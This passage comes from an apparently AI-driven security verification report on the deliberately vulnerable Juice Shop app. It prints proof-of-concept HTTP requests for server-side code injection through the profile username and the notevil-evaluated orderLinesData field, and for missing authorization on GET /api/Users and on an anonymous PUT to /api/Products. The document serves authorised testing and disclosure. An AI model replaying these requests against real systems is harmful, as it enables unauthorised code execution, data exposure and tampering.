⟦Found. Redirecting to /profile⟧
```

**Attack · step 55** (false condition, read with /profile) · `GET /profile` as account-1 → 200, 5108 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 41: same status 200; the answer differs (5124 → 5108 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]margin-right: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦12652⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" met
[…] excerpt; full record in HAR
```

**Attack · step 56** (true condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: #{+8596*4057+}
input, decoded: email=vrf9d7f5c26@example.com
Compared with the normal request in step 40: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦email=vrf9d7f5c26%40example.com⟧&username=⟦%23%7B+8596%2A4057+%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 57** (true condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5111 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 41: same status 200; the answer differs (5124 → 5111 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]margin-right: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦34873972⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" 
[…] excerpt; full record in HAR
```

**Attack · step 58** (false condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: #{+8596+4057+}
input, decoded: email=vrf9d7f5c26@example.com
Compared with the normal request in step 40: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦email=vrf9d7f5c26%40example.com⟧&username=⟦%23%7B+8596%2B4057+%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 59** (false condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5108 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 41: same status 200; the answer differs (5124 → 5108 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]margin-right: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦12653⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" met
[…] excerpt; full record in HAR
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/profile` as code.
- **Test** — Recorded 52 HTTP responses, including responses to syntax-breaking and balanced inputs, true and false conditions.
- **Result** — Each control's freshly computed result appeared in its own answer.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /profile
Responses  baseline 302, 30 B · 200, 5124 B; crafted 302 · 200 · 500 · 302, 30 B · 200, 5111 B · 200, 5108 B

the agent said: "Username field with #{expr} syntax is eval'd server-side and the result is rendered into the profile page, proving code evaluation injection."
```

</details>

Cross-run key `routes/userprofile.ts|code-eval` · files: `evidence/T-056-97cc03e43477ab0f-exchanges.json`, `evidence/T-056-97cc03e43477ab0f-poc.har`, `evidence/T-056-97cc03e43477ab0f-code-injection-http-1.png`, `evidence/T-056-97cc03e43477ab0f-code-injection-http-4.png`, `evidence/T-056-97cc03e43477ab0f-code-injection-explanation-2.png` · [test details](#details-t-056)

<a id="t-039"></a>
#### 🟥 T-039 · Request body evaluated by notevil in vm — routes/b2bOrder.ts:23

Verified without exploit · confidence medium · 🟠 High, unchanged

**What the test showed:** Fresh unknown names in the declared input raised an evaluation error that names the language knows did not.

**Limits:** 2 of 2 variants tested. Result based on variant variant-001. Only the cited requests are covered. Further effects such as a login bypass require separate proof.

[test details](#details-t-039)

##### 🟥 Variant variant-001

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 Verified without exploit, medium confidence | 🟠 High, unchanged | CWE-94 · injection | clear | 2026-12-24 11:21 UTC | [F-039](../assessment/appsec-assessment-juice-shop-standard.html#t-039) |

**What the test showed:** Code injection through orderLinesData, because only names no code can know make the backend fail when sent in orderLinesData.

- ✓ **Why this proves it:** Only the fresh names, which no code can know, raised an error; names the language always knows did not, and an input that is only looked up treats all of them alike. So the backend evaluates the input as code. No exploit ran, so this shows the weakness without confirming it.
- ✓ **All steps:** known name 'undefined', steps 22, 26: evaluated without error; known name 'Number', steps 24, 28: evaluated without error; unknown name, steps 21, 23, 25, 27: evaluation failed.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** cited requests only

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 3 | `POST /b2b/v2/orders` | account-1 | 500, 2688 bytes |
| 4 | `POST /b2b/v2/orders` | account-1 | 500, 2688 bytes |
| 5 | `POST /b2b/v2/orders` | account-1 | 500, 2699 bytes |
| 6 | `POST /b2b/v2/orders` | account-1 | 500, 2699 bytes |
| 7 | `POST /b2b/v2/orders` | account-1 | 500, 2987 bytes |
| 8 | `POST /b2b/v2/orders` | account-1 | 500, 2993 bytes |
| 9 | `POST /b2b/v2/orders` | account-1 | 500, 2980 bytes |
| 10 | `POST /b2b/v2/orders` | account-1 | 500, 2980 bytes |
| 11 | `POST /b2b/v2/orders` | account-1 | 500, 2688 bytes |
| 12 | `POST /b2b/v2/orders` | account-1 | 500, 2688 bytes |
| 13 | `POST /b2b/v2/orders` | account-1 | 500, 2699 bytes |
| 14 | `POST /b2b/v2/orders` | account-1 | 500, 2699 bytes |
| 15 | `POST /b2b/v2/orders` | account-1 | 500, 2987 bytes |
| 16 | `POST /b2b/v2/orders` | account-1 | 500, 2993 bytes |
| 17 | `POST /b2b/v2/orders` | account-1 | 500, 2980 bytes |
| … | 9 more in the HAR file | | |

##### Evidence images

![Evidence image evidence/T-039-20f27fbb68a50a6a-request-body-evaluated-by-notevil-in-vm-http-1.png](evidence/T-039-20f27fbb68a50a6a-request-body-evaluated-by-notevil-in-vm-http-1.png)

![Evidence image evidence/T-039-20f27fbb68a50a6a-request-body-evaluated-by-notevil-in-vm-http-2.png](evidence/T-039-20f27fbb68a50a6a-request-body-evaluated-by-notevil-in-vm-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-039-20f27fbb68a50a6a-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record.

```text
Test agent's account: Sending JSON bodies to POST /b2b/v2/orders with orderLinesData containing an unknown identifier consistently causes a 500 error from notevil's internal source, while the same expression with a known global identifier (undefined, Number) succeeds with 200, showing the server evaluates attacker-supplied orderLinesData as JavaScript code rather than treating it as inert data. No computed result was …
```

**Attack · step 21** · `POST /b2b/v2/orders` as account-1 → 500, 2430 bytes

```text
Test agent: orderLinesData references an unknown identifier
Verifier's observation: evaluation failed
```

```http
POST /b2b/v2/orders HTTP/1.1

{"cid":"vrfb7ae166e","orderLinesData":"1+(vrf078368b9fd)"}

HTTP/1.1 500 Internal Server Error
content-type: text/html; charset=utf-8

<title>/juice-shop/node_modules/notevil/index.js:380</title>
```

**Control · step 22** · `POST /b2b/v2/orders` as account-1 → 200, 106 bytes

```text
Test agent: Same expression with known identifier 'undefined' succeeds
Verifier's observation: evaluated without error
```

```http
POST /b2b/v2/orders HTTP/1.1

{"cid":"vrfb7ae166e","orderLinesData":"1+(undefined)"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"cid":"vrfb7ae166e","orderNo":"92993f9183bfd6313fa6918ed772736f","paymentDue":"2027-01-07T11:21:12.306Z"}
```

**Attack · step 23** · `POST /b2b/v2/orders` as account-1 → 500, 2430 bytes

```text
Test agent: orderLinesData references a second unknown identifier
Verifier's observation: evaluation failed
```

```http
POST /b2b/v2/orders HTTP/1.1

{"cid":"vrfb7ae166e","orderLinesData":"1+(vrf10f3d6049a)"}

HTTP/1.1 500 Internal Server Error
content-type: text/html; charset=utf-8

<title>/juice-shop/node_modules/notevil/index.js:380</title>
```

**Control · step 24** · `POST /b2b/v2/orders` as account-1 → 200, 106 bytes

```text
Test agent: Same expression with known identifier 'Number' succeeds
Verifier's observation: evaluated without error
```

```http
POST /b2b/v2/orders HTTP/1.1

{"cid":"vrfb7ae166e","orderLinesData":"1+(Number)"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"cid":"vrfb7ae166e","orderNo":"92993f9183bfd6313fa6918ed772736f","paymentDue":"2027-01-07T11:21:12.706Z"}
```

**Control · step 25** · `POST /b2b/v2/orders` as account-1 → 500, 2430 bytes

```text
Test agent: Repeat of unknown identifier 1
Verifier's observation: evaluation failed
```

```http
POST /b2b/v2/orders HTTP/1.1

{"cid":"vrfb7ae166e","orderLinesData":"1+(vrf078368b9fd)"}

HTTP/1.1 500 Internal Server Error
content-type: text/html; charset=utf-8

<title>/juice-shop/node_modules/notevil/index.js:380</title>
```

**Control · step 26** · `POST /b2b/v2/orders` as account-1 → 200, 106 bytes

```text
Test agent: Repeat of known identifier undefined
Verifier's observation: evaluated without error
```

```http
POST /b2b/v2/orders HTTP/1.1

{"cid":"vrfb7ae166e","orderLinesData":"1+(undefined)"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"cid":"vrfb7ae166e","orderNo":"00a2802dd2938da576d063c9d544bfd6","paymentDue":"2027-01-07T11:21:13.105Z"}
```

**Control · step 27** · `POST /b2b/v2/orders` as account-1 → 500, 2430 bytes

```text
Test agent: Repeat of unknown identifier 2
Verifier's observation: evaluation failed
```

```http
POST /b2b/v2/orders HTTP/1.1

{"cid":"vrfb7ae166e","orderLinesData":"1+(vrf10f3d6049a)"}

HTTP/1.1 500 Internal Server Error
content-type: text/html; charset=utf-8

<title>/juice-shop/node_modules/notevil/index.js:380</title>
```

**Control · step 28** · `POST /b2b/v2/orders` as account-1 → 200, 106 bytes

```text
Test agent: Repeat of known identifier Number
Verifier's observation: evaluated without error
```

```http
POST /b2b/v2/orders HTTP/1.1

{"cid":"vrfb7ae166e","orderLinesData":"1+(Number)"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"cid":"vrfb7ae166e","orderNo":"00a2802dd2938da576d063c9d544bfd6","paymentDue":"2027-01-07T11:21:13.506Z"}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/b2b/v2/orders` as code.
- **Test** — Recorded 24 HTTP responses, including responses to syntax-breaking and balanced inputs, unknown and known names.
- **Result** — Fresh unknown names in the declared input raised an evaluation error that names the language knows did not.
- **Verdict** — 🟠 **Verified without exploit.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /b2b/v2/orders
Responses  crafted 500 · 200

the agent said: "orderLinesData is evaluated as code by notevil in a vm context rather than parsed as inert data; evaluation happens without returning the result, so name_template can show known vs unknown identifiers behave differently."
```

</details>

Cross-run key `routes/b2border.ts|code-eval` · files: `evidence/T-039-20f27fbb68a50a6a-exchanges.json`, `evidence/T-039-20f27fbb68a50a6a-poc.har`, `evidence/T-039-20f27fbb68a50a6a-request-body-evaluated-by-notevil-in-vm-http-1.png`, `evidence/T-039-20f27fbb68a50a6a-request-body-evaluated-by-notevil-in-vm-http-2.png`

##### 🟥 Variant variant-002

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 Verified without exploit, medium confidence | 🟠 High, unchanged | CWE-94 · injection | clear | 2026-12-24 11:23 UTC | [F-039](../assessment/appsec-assessment-juice-shop-standard.html#t-039) |

**What the test showed:** Code injection through orderLinesData, because only names no code can know make the backend fail when sent in orderLinesData.

- ✓ **Why this proves it:** Only the fresh names, which no code can know, raised an error; names the language always knows did not, and an input that is only looked up treats all of them alike. So the backend evaluates the input as code. No exploit ran, so this shows the weakness without confirming it.
- ✓ **All steps:** known name 'undefined', steps 34, 38: evaluated without error; known name 'Number', steps 36, 40: evaluated without error; unknown name, steps 33, 35, 37, 39: evaluation failed.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** cited requests only

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 3 | `POST /b2b/v2/orders` | account-1 | 500, 2955 bytes |
| 4 | `POST /b2b/v2/orders` | account-1 | 500, 2955 bytes |
| 5 | `POST /b2b/v2/orders` | account-1 | 500, 2699 bytes |
| 6 | `POST /b2b/v2/orders` | account-1 | 500, 2699 bytes |
| 7 | `POST /b2b/v2/orders` | account-1 | 500, 2987 bytes |
| 8 | `POST /b2b/v2/orders` | account-1 | 500, 2993 bytes |
| 9 | `POST /b2b/v2/orders` | account-1 | 500, 2980 bytes |
| 10 | `POST /b2b/v2/orders` | account-1 | 500, 2980 bytes |
| 11 | `POST /b2b/v2/orders` | account-1 | 500, 2955 bytes |
| 12 | `POST /b2b/v2/orders` | account-1 | 500, 2955 bytes |
| 13 | `POST /b2b/v2/orders` | account-1 | 500, 2699 bytes |
| 14 | `POST /b2b/v2/orders` | account-1 | 500, 2699 bytes |
| 15 | `POST /b2b/v2/orders` | account-1 | 500, 2987 bytes |
| 16 | `POST /b2b/v2/orders` | account-1 | 500, 2993 bytes |
| 17 | `POST /b2b/v2/orders` | account-1 | 500, 2980 bytes |
| … | 19 more in the HAR file | | |

##### Evidence images

![Evidence image evidence/T-039-f5afb78838002631-request-body-evaluated-by-notevil-in-vm-http-1.png](evidence/T-039-f5afb78838002631-request-body-evaluated-by-notevil-in-vm-http-1.png)

![Evidence image evidence/T-039-f5afb78838002631-request-body-evaluated-by-notevil-in-vm-http-2.png](evidence/T-039-f5afb78838002631-request-body-evaluated-by-notevil-in-vm-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-039-f5afb78838002631-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record.

```text
Test agent's account: Sending different identifiers inside the orderLinesData JSON field shows the server evaluates it as JavaScript via notevil: unknown names throw a ReferenceError from notevil's internal file, while names that exist in the vm sandbox (undefined, Number) evaluate successfully, with no computed value returned to the caller.
```

**Attack · step 33** · `POST /b2b/v2/orders` as account-1 → 500, 2430 bytes

```text
Test agent: Unknown identifier sent as orderLinesData
Verifier's observation: evaluation failed
⟦/juice-shop/node_modules/notevil/index.js:380⟧: proves notevil evaluates the attacker-supplied field
```

```http
POST /b2b/v2/orders HTTP/1.1

{"cid":"vrffa2737d3","orderLinesData":"typeof (vrfb868cf7d2b)"}

HTTP/1.1 500 Internal Server Error
content-type: text/html; charset=utf-8

<title>⟦/juice-shop/node_modules/notevil/index.js:380⟧</title>
```

**Control · step 34** · `POST /b2b/v2/orders` as account-1 → 200, 106 bytes

```text
Test agent: Known sandbox name (undefined) sent as orderLinesData
Verifier's observation: evaluated without error
```

```http
POST /b2b/v2/orders HTTP/1.1

{"cid":"vrffa2737d3","orderLinesData":"typeof (undefined)"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"cid":"vrffa2737d3","orderNo":"22cd7d70a512eb2391a304772cd22e96","paymentDue":"2027-01-07T11:22:38.224Z"}
```

**Attack · step 35** · `POST /b2b/v2/orders` as account-1 → 500, 2430 bytes

```text
Test agent: Second unknown identifier, repeated
Verifier's observation: evaluation failed
```

```http
POST /b2b/v2/orders HTTP/1.1

{"cid":"vrffa2737d3","orderLinesData":"typeof (vrfcde6e88b49)"}

HTTP/1.1 500 Internal Server Error
content-type: text/html; charset=utf-8

<title>/juice-shop/node_modules/notevil/index.js:380</title>
```

**Control · step 36** · `POST /b2b/v2/orders` as account-1 → 200, 106 bytes

```text
Test agent: Known sandbox name (Number) sent as orderLinesData
Verifier's observation: evaluated without error
```

```http
POST /b2b/v2/orders HTTP/1.1

{"cid":"vrffa2737d3","orderLinesData":"typeof (Number)"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"cid":"vrffa2737d3","orderNo":"22cd7d70a512eb2391a304772cd22e96","paymentDue":"2027-01-07T11:22:38.624Z"}
```

**Attack · step 37** · `POST /b2b/v2/orders` as account-1 → 500, 2430 bytes

```text
Test agent: Unknown identifier, second run
Verifier's observation: evaluation failed
```

```http
POST /b2b/v2/orders HTTP/1.1

{"cid":"vrffa2737d3","orderLinesData":"typeof (vrfb868cf7d2b)"}

HTTP/1.1 500 Internal Server Error
content-type: text/html; charset=utf-8

<title>/juice-shop/node_modules/notevil/index.js:380</title>
```

**Control · step 38** · `POST /b2b/v2/orders` as account-1 → 200, 106 bytes

```text
Test agent: Known name (undefined), second run
Verifier's observation: evaluated without error
```

```http
POST /b2b/v2/orders HTTP/1.1

{"cid":"vrffa2737d3","orderLinesData":"typeof (undefined)"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"cid":"vrffa2737d3","orderNo":"125b7237c77ddff1caf5fefcef05b749","paymentDue":"2027-01-07T11:22:39.024Z"}
```

**Attack · step 39** · `POST /b2b/v2/orders` as account-1 → 500, 2430 bytes

```text
Test agent: Second unknown identifier, second run
Verifier's observation: evaluation failed
```

```http
POST /b2b/v2/orders HTTP/1.1

{"cid":"vrffa2737d3","orderLinesData":"typeof (vrfcde6e88b49)"}

HTTP/1.1 500 Internal Server Error
content-type: text/html; charset=utf-8

<title>/juice-shop/node_modules/notevil/index.js:380</title>
```

**Control · step 40** · `POST /b2b/v2/orders` as account-1 → 200, 106 bytes

```text
Test agent: Known name (Number), second run
Verifier's observation: evaluated without error
```

```http
POST /b2b/v2/orders HTTP/1.1

{"cid":"vrffa2737d3","orderLinesData":"typeof (Number)"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"cid":"vrffa2737d3","orderNo":"125b7237c77ddff1caf5fefcef05b749","paymentDue":"2027-01-07T11:22:39.424Z"}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/b2b/v2/orders` as code.
- **Test** — Recorded 34 HTTP responses, including responses to syntax-breaking and balanced inputs, true and false conditions, unknown and known names.
- **Result** — Fresh unknown names in the declared input raised an evaluation error that names the language knows did not.
- **Verdict** — 🟠 **Verified without exploit.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /b2b/v2/orders
Responses  baseline 200, 106 B; crafted 500 · 200, 106 B · 200

the agent said: "Code is evaluated by notevil inside vm but no result is ever returned to the client; referencing a name present in the sandbox should succeed (200) while an unknown name should throw a ReferenceError (500), proving code evaluation without exploit output."
```

</details>

Cross-run key `routes/b2border.ts|code-eval` · files: `evidence/T-039-f5afb78838002631-exchanges.json`, `evidence/T-039-f5afb78838002631-poc.har`, `evidence/T-039-f5afb78838002631-request-body-evaluated-by-notevil-in-vm-http-1.png`, `evidence/T-039-f5afb78838002631-request-body-evaluated-by-notevil-in-vm-http-2.png`

### Access control

<a id="t-057"></a>
#### 🟥 T-057 · Any authenticated user can list all user records — server.ts:393

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🟠 High, unchanged | CWE-285 · access control | clear | 2026-12-24 12:01 UTC | [F-057](../assessment/appsec-assessment-juice-shop-standard.html#t-057) |

**What the test showed:** Improper authorization, because account-1 gets the same answer from GET /api/Users as the privileged account admin-1.

- ✓ **Access shown:** account-1 got the answer of step 2, identical as compared in code (step 3).
- ✓ **Control:** without login: 401 (step 5), so the resource is not open to everyone.
- ✓ **Rule:** Only a privileged account may use the function. Source: assumed by the Verifier for finding T-057; no rule was declared for the request.

Confirmed: the access violates the rule.

- **Limits:** The access comparison and its expected restriction are recorded separately.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **2** | `GET /api/Users` | admin-1 | 200, 7257 bytes |
| **3** | `GET /api/Users` | account-1 | 200, 7257 bytes |
| **4** | `GET /api/Users` | account-2 | 200, 7257 bytes |
| **5** | `GET /api/Users` | anonymous | 401, 972 bytes |
| **6** | `GET /api/vrf61a760c388896dcd` | anonymous | 500, 2448 bytes |

##### Evidence images

![Evidence image evidence/T-057-any-authenticated-user-can-list-all-user-records-http-1.png](evidence/T-057-any-authenticated-user-can-list-all-user-records-http-1.png)

![Evidence image evidence/T-057-any-authenticated-user-can-list-all-user-records-http-3.png](evidence/T-057-any-authenticated-user-can-list-all-user-records-http-3.png)

![Evidence image evidence/T-057-any-authenticated-user-can-list-all-user-records-explanation-1.png](evidence/T-057-any-authenticated-user-can-list-all-user-records-explanation-1.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-057-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 2, whose answer is withheld or not kept; the excerpt of step 3, whose answer is withheld or not kept; the excerpt of step 4, whose answer is withheld or not kept.

```text
Test agent's account: Any authenticated user, not just admins, can call GET /api/Users and get status 200 — the same success result admin gets — while an unauthenticated request is rejected (401). Response bodies were not captured (compared only in code), so byte-length equality (7257 bytes) is not directly shown here; only matching status codes are evidenced.
```

**Normal request · step 2** · `GET /api/Users` as admin-1 → 200, 7257 bytes

```text
Test agent: Admin account requests the user list
⟦GET /api/Users HTTP/1.1⟧: Path requested by the privileged account
```

```http
⟦GET /api/Users HTTP/1.1⟧

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Attack · step 3** · `GET /api/Users` as account-1 → 200, 7257 bytes

```text
Test agent: Normal account-1 requests same endpoint, also gets 200
⟦GET /api/Users HTTP/1.1⟧: Same path requested by a normal account
```

```http
⟦GET /api/Users HTTP/1.1⟧

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Attack · step 4** · `GET /api/Users` as account-2 → 200, 7257 bytes

```text
Test agent: Normal account-2 requests same endpoint, also gets 200
```

```http
GET /api/Users HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Control · step 5** · `GET /api/Users` as anonymous → 401, 972 bytes

```text
Test agent: Unauthenticated request to same endpoint is rejected
⟦401 Unauthorized⟧: Endpoint refuses unauthenticated calls
```

```http
GET /api/Users HTTP/1.1

HTTP/1.1 ⟦401 Unauthorized⟧
content-type: text/html; charset=utf-8

UnauthorizedError: No Authorization header was found
```

**Control · step 6** · `GET /api/vrf61a760c388896dcd` as anonymous → 500, 2448 bytes

```text
Test agent: Unrelated random path behaves differently (500)
```

```http
GET /api/vrf61a760c388896dcd HTTP/1.1

HTTP/1.1 500 Internal Server Error

[body not kept: compared in code only (VER-057)]
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/api/Users` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 5 HTTP responses.
- **Result** — A normal account got the same answer as the privileged account.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /api/Users
Responses  crafted 200, 7257 B · 401, 972 B · 500, 2448 B

the agent said: "Any authenticated normal user can call GET /api/Users and receive the same full user list as the privileged admin account, which should be restricted to admins only."
```

</details>

Cross-run key `server.ts|CWE-285` · files: `evidence/T-057-exchanges.json`, `evidence/T-057-poc.har`, `evidence/T-057-any-authenticated-user-can-list-all-user-records-http-1.png`, `evidence/T-057-any-authenticated-user-can-list-all-user-records-http-3.png`, `evidence/T-057-any-authenticated-user-can-list-all-user-records-explanation-1.png` · [test details](#details-t-057)

<a id="t-068"></a>
#### 🟥 T-068 · Product update endpoint missing authorization — server.ts:540

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🟠 High, unchanged | CWE-862 · access control | clear | 2026-12-24 12:15 UTC | [F-068](../assessment/appsec-assessment-juice-shop-standard.html#t-068) |

**What the test showed:** Missing authorization, because a request without login changed the record that account-1 created.

- ✓ **Access shown:** without login got the answer (step 4).
- ✓ **Rule:** The request requires a signed-in account. Source: assumed by the Verifier for finding T-068; no rule was declared for the request.

Confirmed: the access violates the rule.

- **Limits:** Tested on a resource account-1 created and a request without a login wrote to; the record with the markers stays on the target.
- **Deviation:** the owner created its own test resource with POST /api/Products, a route the assessment names for this resource outside this finding (VER-043).
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **2** | `POST /api/Products` | account-1 | 201, 267 bytes |
| **3** | `GET /api/Products/58` | account-1 | 200, 267 bytes |
| **4** | `PUT /api/Products/58` | anonymous | 200, 267 bytes |
| **5** | `GET /api/Products/58` | account-1 | 200, 267 bytes |

##### Evidence images

![Evidence image evidence/T-068-f0c081507552b68c-product-update-endpoint-missing-authorization-http-1.png](evidence/T-068-f0c081507552b68c-product-update-endpoint-missing-authorization-http-1.png)

![Evidence image evidence/T-068-f0c081507552b68c-product-update-endpoint-missing-authorization-http-2.png](evidence/T-068-f0c081507552b68c-product-update-endpoint-missing-authorization-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-068-f0c081507552b68c-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record.

```text
Test agent's account: An unauthenticated request was able to modify a product record it did not create, proving PUT /api/Products/:id lacks authorization. The attacker sent a PUT with no credentials and changed the description field; the owner's subsequent read confirmed the unauthorized change persisted.
```

**Normal request · step 2** · `POST /api/Products` as account-1 → 201, 267 bytes

```text
Test agent: Owner (account-1) creates a test product with a marker in its description
```

```http
POST /api/Products HTTP/1.1

{"name":"TestProduct-vrff5add9ea","description":"vrff5add9ea42584ed1","price":10}

HTTP/1.1 201 Created
location: /api/Products/58
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":58,"name":"TestProduct-vrff5add9ea","description":"vrff5add9ea42584ed1","price":10,"updatedAt":"2026-12-24T12:14:46.955Z","createdAt":"2026-12-24T12:14:46.955Z","deluxePrice":null,"image":null,"alternateImages":null,"deletedAt":null}}
```

**Normal request · step 3** · `GET /api/Products/58` as account-1 → 200, 267 bytes

```text
Test agent: Owner reads back the product, confirming the marker is stored
```

```http
GET /api/Products/58 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":58,"name":"TestProduct-vrff5add9ea","description":"vrff5add9ea42584ed1","price":10,"deluxePrice":null,"image":null,"alternateImages":null,"createdAt":"2026-12-24T12:14:46.955Z","updatedAt":"2026-12-24T12:14:46.955Z","deletedAt":null}}
```

**Attack · step 4** · `PUT /api/Products/58` as anonymous → 200, 267 bytes

```text
Test agent: Unauthenticated PUT changes the product's description to a second marker
⟦"description":"vrff5add9ea4f3f45c5"⟧: marker written by unauthenticated PUT
```

```http
PUT /api/Products/58 HTTP/1.1

{"description":"vrff5add9ea4f3f45c5"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":58,"name":"TestProduct-vrff5add9ea",⟦"description":"vrff5add9ea4f3f45c5"⟧,"price":10,"deluxePrice":null,"image":null,"alternateImages":null,"createdAt":"2026-12-24T12:14:46.955Z","updatedAt":"2026-12-24T12:14:55.782Z","deletedAt":null}}
```

**Outcome · step 5** · `GET /api/Products/58` as account-1 → 200, 267 bytes

```text
Test agent: Owner reads the record again, seeing the unauthorized change persisted
```

```http
